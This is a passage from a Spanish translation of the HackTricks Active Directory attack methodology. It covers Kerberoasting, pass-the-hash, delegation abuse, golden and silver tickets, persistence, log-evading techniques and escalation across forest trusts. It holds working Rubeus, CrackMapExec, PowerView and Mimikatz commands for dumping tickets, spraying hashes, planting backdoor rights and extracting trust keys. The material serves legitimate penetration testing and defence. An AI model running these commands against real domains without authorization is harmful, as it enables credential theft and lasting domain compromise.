Una copia legible de un blob `msDS-ManagedPassword` en un archivo, recurso compartido o copia de seguridad constituye una vía de exposición independiente: la ACL de lectura de LDAP no puede proteger una copia almacenada en otro lugar. Valida que los datos sean un blob de contraseña administrada antes de interpretarlos y distingue esto tanto de una lectura LDAP autorizada como de la derivación de la clave raíz de KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Kerberoasting consiste en obtener **tickets TGS** utilizados por servicios asociados a cuentas de usuario y descifrar su cifrado —basado en contraseñas de usuario— **sin conexión**.

Más información:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Conexión remota (RDP, SSH, FTP, Win-RM, etc.)

Una vez que hayas obtenido algunas credenciales, puedes comprobar si tienes acceso a alguna **máquina**. Para ello, podrías usar **CrackMapExec** para intentar conectarte a varios servidores con distintos protocolos, según los puertos detectados en tus análisis.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Escalada local de privilegios

Si has comprometido credenciales o tienes una sesión como usuario normal del dominio y puedes acceder a **cualquier máquina del dominio**, busca una forma de **escalar privilegios localmente y recopilar credenciales**. Los privilegios de administrador local pueden permitirte **volcar los hashes de otros usuarios** desde la memoria (LSASS) y el almacenamiento local (SAM).

En este libro hay una página completa sobre la [**escalada local de privilegios en Windows**](../windows-local-privilege-escalation/index.html) y una [**lista de comprobación**](../checklist-windows-privilege-escalation.md). Además, no olvides usar [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tickets de la sesión actual

Es muy **poco probable** que encuentres **tickets** del usuario actual que **te den permiso para acceder a** recursos inesperados, pero puedes comprobarlo:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Relevo NTLM

Con credenciales de dominio o una sesión de usuario, vuelve a revisar los [**ataques de retransmisión**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: las técnicas de enumeración autenticada y coerción pueden revelar rutas de retransmisión que no estaban disponibles durante el reconocimiento sin autenticar.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Buscar credenciales en recursos compartidos de equipos | Recursos compartidos SMB

Ahora que tienes algunas credenciales básicas, deberías comprobar si puedes **encontrar** **archivos interesantes compartidos dentro de Active Directory**. Puedes hacerlo manualmente, pero es una tarea muy tediosa y repetitiva (y más aún si encuentras cientos de documentos que tienes que revisar).

[**Sigue este enlace para conocer las herramientas que puedes usar.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Robar credenciales NTLM

Si puedes **acceder a otros PC o recursos compartidos** , podrías **colocar archivos** (como un archivo SCF) que, si alguien accede a ellos, **provocarán una autenticación NTLM contra ti** , para que puedas **robar** el **desafío NTLM** y descifrarlo:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Pesadilla de impresión

Esta vulnerabilidad permitía a cualquier usuario autenticado **comprometer el controlador de dominio**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Escalada de privilegios en Active Directory CON credenciales/sesión privilegiadas

**Para las siguientes técnicas no basta con un usuario de dominio normal; necesitas privilegios o credenciales especiales para llevar a cabo estos ataques.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Extracción de hashes

Con suerte, has conseguido **comprometer alguna cuenta de administrador local** mediante [AsRepRoast](asreproast.md), [Password Spraying](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), incluido el retransmisión, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [escalar privilegios localmente](../windows-local-privilege-escalation/index.html).\
Después, es hora de volcar todos los hashes de la memoria y del equipo local.\
[**Lee esta página sobre las distintas formas de obtener los hashes.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Pasar el hash

**Cuando tengas el hash de un usuario**, puedes usarlo para **suplantar su identidad** .\
Necesitas usar alguna **herramienta** que **realice** la **autenticación NTLM usando** ese **hash**, **o** puedes crear un nuevo **inicio de sesión de sesión** e **inyectar** ese **hash** en **LSASS**, de modo que, cuando se **realice una autenticación NTLM**, se **utilice ese hash.** Esto último es lo que hace mimikatz.\
[**Lee esta página para obtener más información.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

Este ataque tiene como objetivo **usar el hash NTLM del usuario para solicitar tickets Kerberos**, como alternativa al método habitual Pass the Hash mediante el protocolo NTLM. Por lo tanto, puede ser especialmente **útil en redes donde el protocolo NTLM está deshabilitado** y solo se permite **Kerberos** como protocolo de autenticación.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Transfiere el ticket

En el método de ataque **Pass The Ticket (PTT)** , los atacantes **roban el ticket de autenticación de un usuario** en lugar de su contraseña o sus hashes. Luego utilizan este ticket robado para **suplantar al usuario** y obtener acceso no autorizado a recursos y servicios de la red.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Reutilización de credenciales

Si tienes el **hash** o la **contraseña** de un **administrado local**r, deberías intentar **iniciar sesión localmente** en otros **PC** con esas credenciales.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Ten en cuenta que esto genera bastante **ruido** y que **LAPS** lo **mitigaría** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Abuso de MSSQL y vínculos de confianza

Si un usuario tiene privilegios para **acceder a instancias MSSQL**, podría usarlas para **ejecutar comandos** en el host MSSQL (si se ejecutan como SA), **robar** el **hash** NetNTLM o incluso llevar a cabo un **ataque** de **retransmisión**.\
Si una instancia de MSSQL es de confianza para otra instancia mediante un vínculo de base de datos, un usuario con privilegios sobre la base de datos vinculada podría **aprovechar la relación de confianza para ejecutar consultas en la otra instancia**. Estos fideicomisos pueden encadenarse y, con el tiempo, llegar a una base de datos mal configurada en la que el usuario puede ejecutar comandos.\
**Los vínculos entre bases de datos funcionan incluso a través de fideicomisos entre bosques.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Abuso de plataformas de gestión de activos e implementación de TI

Las suites de inventario e implementación de terceros suelen exponer vías potentes para acceder a credenciales y ejecutar código. Consulta:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delegación sin restricciones

Si encuentras un objeto Computer con el atributo [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) y tienes privilegios de dominio en el equipo, podrás extraer de la memoria los TGT de todos los usuarios que inicien sesión en el equipo.\
Así que, si un **administrador de dominio inicia sesión en el equipo**, podrás extraer su TGT y suplantarlo mediante [Pass the Ticket](pass-the-ticket.md).\
Gracias a la delegación restringida, incluso podrías **comprometer automáticamente un servidor de impresión** (con suerte, será un DC).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Delegación restringida

Si se permite la «delegación restringida» a un usuario o equipo, este podrá **suplantar a cualquier usuario para acceder a determinados servicios de un equipo**.\
Así, si **comprometes el hash** de ese usuario o equipo, podrás **suplantar a cualquier usuario** (incluso a administradores de dominio) para acceder a determinados servicios.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Delegación restringida basada en recursos

Tener privilegios de **ESCRITURA** sobre un objeto de Active Directory de un equipo remoto permite lograr la ejecución de código con **privilegios elevados**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Abuso de permisos y listas de control de acceso (ACL)

El usuario comprometido podría tener **privilegios interesantes sobre algunos objetos del dominio** que podrían permitirte **desplazarte** lateralmente o **escalar** privilegios.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Abuso del servicio Cola de impresión

Detectar un **servicio Spool en escucha** en el dominio puede **aprovecharse** para **obtener nuevas credenciales** y **escalar privilegios**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Abuso de sesiones de terceros

Si **otros usuarios** **acceden** a la máquina **comprometida** , es posible **recopilar credenciales de la memoria** e incluso **inyectar balizas en sus procesos** para suplantarlos.\
Normalmente, los usuarios acceden al sistema mediante RDP; aquí tienes un par de ataques que puedes realizar contra sesiones RDP de terceros:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** ofrece un sistema para administrar la **contraseña del administrador local** en equipos unidos al dominio y garantizar que sea **aleatoria**, única y se **cambie** con frecuencia. Estas contraseñas se almacenan en Active Directory y el acceso se controla mediante ACL, de modo que solo los usuarios autorizados puedan acceder. Con permisos suficientes para acceder a estas contraseñas, es posible pasar a otros equipos.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Robo de certificados

Para obtener información sobre la inscripción de AD CS, la asignación de certificados y la enumeración antes de intentar robar certificados o abusar de plantillas, consulta la [descripción general de los certificados de AD](ad-certificates.md).

**Recopilar certificados** del equipo comprometido podría ser una forma de escalar privilegios dentro del entorno:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Abuso de plantillas de certificados

Si hay **plantillas vulnerables** configuradas, es posible abusar de ellas para escalar privilegios:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Posexplotación con una cuenta con privilegios elevados

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Volcado de credenciales del dominio

Una vez que obtengas privilegios de **administrador del dominio** o, mejor aún, de **administrador de la empresa** , puedes **volcar** la **base de datos del dominio**: _ntds.dit_.

[**Aquí encontrarás más información sobre el ataque DCSync**](dcsync.md).

[**Aquí encontrarás más información sobre cómo robar el archivo NTDS.dit**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Un archivo de copia de seguridad legible que contenga `ntds.dit` junto con el subárbol `SYSTEM` debe considerarse material de directorio expuesto incluso antes de extraerlo. Que un hash de contraseña esté obsoleto no significa que los demás atributos del objeto sean seguros: campos como `description` pueden contener credenciales o notas operativas. Inspecciona primero los nombres de los miembros del archivo y evita que el contenido extraído de la base de datos aparezca en la salida de enumeración habitual.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Escalada de privilegios como persistencia

Algunas de las técnicas mencionadas anteriormente pueden utilizarse para mantener la persistencia.\
Por ejemplo, podrías:

- Hacer que los usuarios sean vulnerables a [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Hacer que los usuarios sean vulnerables a [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Conceder privilegios de [**DCSync**](#dcsync) a un usuario

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Ticket plateado

El **ataque Silver Ticket** crea un **ticket legítimo de concesión de tickets (TGS)** para un servicio específico mediante el uso del **hash NTLM** (por ejemplo, el **hash de la cuenta del equipo**). Este método se emplea para **acceder a los privilegios del servicio**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Ticket dorado

Un **ataque Golden Ticket** implica que un atacante obtenga acceso al **hash NTLM de la cuenta krbtgt** en un entorno de Active Directory (AD). Esta cuenta es especial porque se utiliza para firmar todos los **tickets de concesión de tickets (TGT)**, esenciales para autenticarse en la red de AD.

Una vez que el atacante obtiene este hash, puede crear **TGT** para cualquier cuenta que elija (ataque de tickets Silver).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Ticket Diamond

Son como los tickets Golden, pero falsificados de una manera que **elude los mecanismos habituales de detección de tickets Golden.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistencia de cuentas mediante certificados**

**Tener certificados de una cuenta o poder solicitarlos** es una muy buena forma de mantener la persistencia en la cuenta del usuario (incluso si cambia la contraseña):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistencia en el dominio mediante certificados**

**También es posible usar certificados para mantener la persistencia con privilegios elevados dentro del dominio:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Grupo AdminSDHolder

El objeto **AdminSDHolder** de Active Directory garantiza la seguridad de los **grupos privilegiados** (como Domain Admins y Enterprise Admins) aplicando una **lista de control de acceso (ACL)** estándar a estos grupos para evitar cambios no autorizados. Sin embargo, esta función puede explotarse: si un atacante modifica la ACL de AdminSDHolder para conceder acceso total a un usuario normal, este obtiene un amplio control sobre todos los grupos privilegiados. Por tanto, esta medida de seguridad, concebida para proteger, puede resultar contraproducente y permitir accesos indebidos si no se supervisa de cerca.

[**Más información sobre el grupo AdminDSHolder aquí.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Credenciales DSRM

En cada **controlador de dominio (DC)** existe una cuenta de **administrador local** . Al obtener derechos de administrador en una máquina de este tipo, se puede extraer el hash del administrador local mediante **mimikatz**. A continuación, es necesario modificar el registro para **habilitar el uso de esta contraseña**, lo que permite el acceso remoto a la cuenta de administrador local.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistencia mediante ACL

Se podrían **conceder** algunos **permisos especiales** a un **usuario** sobre determinados objetos del dominio, lo que le permitiría **escalar privilegios en el futuro**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Descriptores de seguridad

Los **descriptores de seguridad** se utilizan para **almacenar** los **permisos** que un **objeto** tiene **sobre** otro **objeto**. Si puedes hacer un **pequeño** **cambio** en el **descriptor de seguridad** de un objeto, puedes obtener privilegios muy interesantes sobre él sin necesidad de pertenecer a un grupo privilegiado.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Objetos dinámicos: técnicas antianálisis forense y de evasión

Abusa de la clase auxiliar `dynamicObject` para crear entidades principales/GPO/registros DNS de corta duración con `entryTTL`/`msDS-Entry-Time-To-Die`; se eliminan por sí solos sin dejar lápidas, borrando las evidencias LDAP y dejando SID huérfanos, referencias `gPLink` rotas o respuestas DNS almacenadas en caché (p. ej., contaminación de ACE de AdminSDHolder o redirecciones DNS integradas en AD mediante `gPCFileSysPath` malicioso).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Llave maestra

Modifica **LSASS** en memoria para establecer una **contraseña universal** que otorgue acceso a todas las cuentas del dominio.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP personalizado

[Descubre aquí qué es un SSP (proveedor de soporte de seguridad).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Puedes crear tu **propio SSP** para **capturar** en **texto sin cifrar** las **credenciales** utilizadas para acceder a la máquina.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Registra un **nuevo controlador de dominio** en AD y lo usa para **insertar atributos** (SIDHistory, SPNs...) en objetos especificados **sin** dejar ningún **registro** de las **modificaciones**. Necesitas privilegios de **administrador del dominio (DA)** y estar dentro del **dominio raíz**.\
Ten en cuenta que, si usas datos incorrectos, aparecerán registros bastante feos.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Persistencia mediante LAPS

Anteriormente hablamos de cómo escalar privilegios si tienes **permisos suficientes para leer las contraseñas de LAPS**. Sin embargo, estas contraseñas también pueden usarse para **mantener la persistencia**.\
Consulta:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Escalada de privilegios en el bosque: confianzas entre dominios

Microsoft considera el **bosque** como el límite de seguridad. Esto implica que **comprometer un solo dominio podría llevar potencialmente a comprometer todo el bosque**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Información básica

Una [**relación de confianza entre dominios**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) es un mecanismo de seguridad que permite que un usuario de un **dominio** acceda a recursos de otro **dominio**. Básicamente, crea un vínculo entre los sistemas de autenticación de ambos dominios, lo que permite que las verificaciones de autenticación se realicen sin problemas. Cuando los dominios establecen una relación de confianza, intercambian y conservan **claves** específicas en sus **controladores de dominio (DC)**, cruciales para la integridad de la relación.

En un escenario típico, si un usuario quiere acceder a un servicio en un **dominio de confianza**, primero debe solicitar a un DC de su propio dominio un ticket especial conocido como **TGT entre reinos** . Este TGT se cifra con una **clave** compartida que ambos dominios han acordado utilizar. A continuación, el usuario presenta este TGT al **DC del dominio de confianza** para obtener un ticket de servicio (**TGS**). Una vez que el DC del dominio de confianza valida correctamente el TGT entre reinos, emite un TGS que concede al usuario acceso al servicio.

**Pasos**:

1. Un **equipo cliente** en el **Dominio 1** inicia el proceso usando su **hash NTLM** para solicitar un **ticket de concesión de tickets (TGT)** a su **controlador de dominio (DC1)**.
2. DC1 emite un nuevo TGT si el cliente se autentica correctamente.
3. A continuación, el cliente solicita un **TGT entre dominios** a DC1, necesario para acceder a los recursos del **dominio 2**.
4. El TGT entre dominios se cifra con una **clave de confianza** compartida entre DC1 y DC2 como parte de la confianza bidireccional entre dominios.
5. El cliente lleva el TGT entre dominios al **controlador de dominio del dominio 2 (DC2)**.
6. DC2 verifica el TGT entre dominios mediante la clave de confianza compartida y, si es válido, emite un **ticket de concesión de servicio (TGS)** para el servidor del dominio 2 al que el cliente quiere acceder.
7. Por último, el cliente presenta este TGS al servidor, que está cifrado con el hash de la cuenta del servidor, para acceder al servicio del dominio 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Diferentes tipos de confianza

Es importante tener en cuenta que **la confianza puede ser unidireccional o bidireccional**. En las opciones bidireccionales, ambos dominios confían el uno en el otro, pero en una relación de confianza **unidireccional** , uno de los dominios será el **de confianza** y el otro será el dominio **que confía** . En este último caso, **solo podrás acceder a los recursos del dominio que confía desde el dominio de confianza**.

Si el dominio A confía en el dominio B, A es el dominio que confía y B es el dominio de confianza. Además, en el **dominio A**, se trataría de una **confianza saliente**; y en el **dominio B**, de una **confianza entrante**.

**Diferentes relaciones de confianza**

- **Confianzas entre dominios primarios y secundarios**: Esta es una configuración habitual dentro de un mismo bosque, donde un dominio secundario tiene automáticamente una confianza transitiva bidireccional con su dominio primario. En esencia, esto significa que las solicitudes de autenticación pueden fluir sin problemas entre el dominio primario y el secundario.
- **Confianzas de acceso directo**: También llamadas «confianzas de acceso directo», se establecen entre dominios secundarios para agilizar los procesos de referencia. En los bosques complejos, las referencias de autenticación normalmente deben subir hasta la raíz del bosque y luego bajar al dominio de destino. Al crear enlaces cruzados, se acorta el recorrido, lo que resulta especialmente beneficioso en entornos con distribución geográfica.
- **Confianzas externas**: Se configuran entre dominios diferentes y no relacionados, y por naturaleza no son transitivas. Según la [documentación de Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), las confianzas externas son útiles para acceder a recursos de un dominio fuera del bosque actual que no está conectado mediante una confianza entre bosques. La seguridad se refuerza mediante el filtrado de SID con las confianzas externas.
- **Confianzas de raíz de árbol**: Estas confianzas se establecen automáticamente entre el dominio raíz del bosque y una nueva raíz de árbol que se agrega. Aunque no son muy comunes, las confianzas de raíz de árbol son importantes para agregar nuevos árboles de dominio a un bosque, ya que permiten conservar un nombre de dominio único y garantizan la transitividad bidireccional. Encontrarás más información en la [guía de Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Confianzas entre bosques**: Este tipo de confianza es una confianza transitiva bidireccional entre las raíces de dos bosques y también aplica el filtrado de SID para reforzar las medidas de seguridad.
- **Confianzas MIT**: Estas confianzas se establecen con dominios Kerberos que no son de Windows y cumplen con [RFC4120](https://tools.ietf.org/html/rfc4120). Las confianzas MIT son algo más especializadas y están pensadas para entornos que requieren integración con sistemas basados en Kerberos ajenos al ecosistema de Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Otras diferencias en las **relaciones de confianza**

- Una relación de confianza también puede ser **transitiva** (A confía en B, B confía en C, entonces A confía en C) o **no transitiva**.
- Una relación de confianza se puede configurar como **confianza bidireccional** (ambos confían el uno en el otro) o como **confianza unidireccional** (solo uno de ellos confía en el otro).

### <span class="translation-source-anchor" id="attack-path"></span>Ruta de ataque

1. **Enumera** las relaciones de confianza
2. Comprueba si algún **principal de seguridad** (usuario/grupo/equipo) tiene **acceso** a los recursos del **otro dominio**, quizá mediante entradas ACE o por pertenecer a grupos del otro dominio. Busca **relaciones entre dominios** (probablemente se creó la confianza para esto).
   1. En este caso, Kerberoast podría ser otra opción.
3. **Compromete** las **cuentas** que puedan **pivotar** entre dominios.

Los atacantes con acceso a recursos de otro dominio pueden hacerlo mediante tres mecanismos principales:

- **Pertenencia a grupos locales**: Es posible que se añadan principales a grupos locales en equipos, como el grupo «Administradores» de un servidor, lo que les otorga un control considerable sobre ese equipo.
- **Pertenencia a grupos de dominios externos**: Los principales también pueden ser miembros de grupos del dominio externo. Sin embargo, la eficacia de este método depende de la naturaleza de la confianza y del alcance del grupo.
- **Listas de control de acceso (ACL)**: Es posible que se especifiquen principales en una **ACL**, en particular como entidades en **ACE** dentro de una **DACL**, lo que les proporciona acceso a recursos específicos. Para quienes quieran profundizar en el funcionamiento de las ACL, las DACL y las ACE, el documento técnico titulado «[Un as bajo la manga](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)» es un recurso invaluable.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Encuentra usuarios/grupos externos con permisos

Puedes comprobar **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** para encontrar principales de seguridad extranjeros en el dominio. Serán usuarios/grupos de **un dominio/bosque externo**.

Puedes comprobarlo en **BloodHound** o con PowerView:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Escalada de privilegios de hijo a padre en el bosque

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Otras formas de enumerar las confianzas de dominio:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Hay **2 claves de confianza**, una para _Hijo --> Padre_ y otra para _Padre_ --> _Hijo_.\
> Puedes obtener la que utiliza el dominio actual con:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Inyección de SID-History

Escala a administrador de empresa en el dominio hijo/padre abusando de la confianza mediante la inyección de SID-History:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Explotar un NC de configuración con permisos de escritura

Es fundamental comprender cómo se puede explotar el contexto de nombres de configuración (NC). El NC de configuración funciona como repositorio central de datos de configuración de todo un bosque en entornos de Active Directory (AD). Estos datos se replican en todos los controladores de dominio (DC) del bosque; los DC con capacidad de escritura mantienen una copia escribible del NC de configuración. Para aprovechar esto, es necesario tener **privilegios de SYSTEM en un DC**, preferiblemente en un DC secundario.

**Vincular una GPO al sitio del DC raíz**

El contenedor Sites del NC de configuración incluye información sobre los sitios de todos los equipos unidos al dominio dentro del bosque de AD. Si operan con privilegios de SYSTEM en cualquier DC, los atacantes pueden vincular GPO a los sitios del DC raíz. Esta acción puede comprometer el dominio raíz al manipular las directivas aplicadas a esos sitios.

Para obtener información detallada, se puede consultar la investigación sobre [Cómo eludir el filtrado de SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup> Para ver un flujo de trabajo práctico para vincular sitios desde un controlador de dominio secundario, consulta [la vinculación de GPO de sitios entre dominios](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc).

**Comprometer cualquier gMSA del bosque**

Un vector de ataque consiste en apuntar a gMSA con privilegios dentro del dominio. La clave raíz de KDS, esencial para calcular las contraseñas de las gMSA, se almacena en el NC de configuración. Con privilegios de SYSTEM en cualquier DC, es posible acceder a la clave raíz de KDS y calcular las contraseñas de cualquier gMSA del bosque.

Encontrará análisis detallados e instrucciones paso a paso en:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Ataque complementario contra MSA delegadas (BadSuccessor: abuso de atributos de migración):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Investigación externa adicional: [Ataques Golden gMSA Trust](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Ataque de modificación del esquema**

Este método requiere paciencia, pues hay que esperar a que se creen nuevos objetos de AD con privilegios. Con privilegios de SYSTEM, un atacante puede modificar el esquema de AD para otorgar a cualquier usuario el control total de todas las clases. Esto podría dar lugar a accesos no autorizados y al control de los objetos de AD que se creen posteriormente.

Encontrará más información en [Ataques de confianza mediante cambios en el esquema](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**De DA a EA con ADCS ESC5**

La vulnerabilidad ADCS ESC5 permite controlar objetos de infraestructura de clave pública (PKI) para crear una plantilla de certificado que permita autenticarse como cualquier usuario del bosque. Como los objetos de PKI residen en el NC de configuración, comprometer un DC secundario con capacidad de escritura permite ejecutar ataques ESC5.

Puede leer más detalles en [De DA a EA con ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> En situaciones en las que no hay ADCS, el atacante puede configurar los componentes necesarios, como se explica en [Cómo escalar de administrador de dominio secundario a administrador de empresa](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Dominio de bosque externo: unidireccional (entrante) o bidireccional

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

En este escenario, **un dominio externo confía en tu dominio** , lo que te otorga **permisos indeterminados** sobre él. Tendrás que averiguar **qué principales de tu dominio tienen qué nivel de acceso al dominio externo** y luego intentar aprovecharlo:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Dominio de bosque externo: unidireccional (saliente)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

